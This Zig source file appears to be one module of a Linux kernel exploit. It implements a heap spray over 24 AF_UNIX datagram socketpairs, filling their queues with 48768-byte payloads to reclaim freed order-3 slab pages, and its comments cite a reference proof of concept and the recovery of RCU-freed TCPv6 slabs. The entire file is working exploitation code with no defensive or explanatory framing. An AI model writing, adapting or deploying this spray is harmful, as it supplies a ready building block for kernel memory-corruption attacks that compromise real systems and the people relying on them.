//! AF_UNIX SOCK_DGRAM spray that reclaims freed order-3 slab pages as
//! skb linear data (48768-byte payloads).  Follows the reference PoC:
//! 24 socketpairs, SO_RCVBUF = 2 MiB on the receiver, send until EAGAIN,
//! drain by recv() before re-sending a new payload.
//!
//! Error style: `init()` / `spray()` return error unions; fds are `?fd_t`
//! optionals.  A full send queue (`WouldBlock`/`NoBufferSpace`) is the normal
//! end of a fill round, not an error; if nothing at all could be sent,
//! `spray()` returns `error.NoDatagramSent`.

const std = @import("std");
const sys = @import("sys.zig");
const log = @import("log.zig");
const target = @import("target.zig");

pub const PAIRS: usize = 24;

pub const Uds = struct {
    sv: [PAIRS][2]?sys.fd_t = @splat(.{ null, null }),
    cnt: [PAIRS]u32 = @splat(0),
    used: usize = 0,
    drain_buf: [target.DGRAM_LEN]u8 = undefined,

    /// Create all socketpairs.  On failure every already-created fd is
    /// closed again before the error is returned.
    pub fn init(self: *Uds) !void {
        self.* = .{};
        errdefer self.deinit();
        var s: usize = 0;
        while (s < PAIRS) : (s += 1) {
            const p = try sys.socketpair(sys.AF.UNIX, sys.SOCK.DGRAM | sys.SOCK.CLOEXEC, 0);
            self.sv[s] = .{ p.a, p.b };
            self.used += 1;
            self.cnt[s] = 0;
            // Reference uses 1<<21 (2 MiB); the kernel doubles it internally.
            try sys.setsockoptInt(p.a, sys.SOL.SOCKET, sys.SO.RCVBUF, 1 << 21);
        }
        log.print("[*] uds pairs={d}\n", .{self.used});
    }

    pub fn deinit(self: *Uds) void {
        var s: usize = 0;
        while (s < self.used) : (s += 1) {
            if (self.sv[s][0]) |fd| sys.closeFd(fd);
            if (self.sv[s][1]) |fd| sys.closeFd(fd);
            self.sv[s] = .{ null, null };
        }
        self.used = 0;
    }

    /// Per pair: drain its queue, then immediately re-fill it with `payload`
    /// (same order as the reference `uds_send_all`, so freed order-3 pages
    /// are reallocated right away by the same socketpair).
    /// Returns the number of 48768-byte datagrams sent.
    pub fn spray(self: *Uds, payload: *const [target.DGRAM_LEN]u8) !u32 {
        return self.sprayRange(payload, 0, self.used);
    }

    /// Spray only pairs in `[from, to)` (used to allocate order-3 frag pages
    /// on every CPU's PCP list when recovering RCU-freed TCPv6 slabs).
    pub fn sprayRange(self: *Uds, payload: *const [target.DGRAM_LEN]u8, from: usize, to: usize) !u32 {
        var total: u32 = 0;
        const limit = @min(to, self.used);
        var s: usize = from;
        while (s < limit) : (s += 1) {
            const rx = self.sv[s][0] orelse continue;
            const tx = self.sv[s][1] orelse continue;

            var left = self.cnt[s];
            self.cnt[s] = 0;
            while (left > 0) : (left -= 1) {
                const n = sys.recv(rx, &self.drain_buf, sys.MSG.DONTWAIT) catch |e| switch (e) {
                    error.WouldBlock => break,
                    else => return e,
                };
                if (n == 0) break;
            }
            while (true) {
                const n = sys.send(tx, payload[0..target.DGRAM_LEN], sys.MSG.DONTWAIT) catch |e| switch (e) {
                    error.WouldBlock, error.NoBufferSpace => break,
                    else => return e,
                };
                if (n != target.DGRAM_LEN) return error.ShortDatagram;
                self.cnt[s] += 1;
                total += 1;
            }
        }
        if (total == 0) return error.NoDatagramSent;
        return total;
    }
};
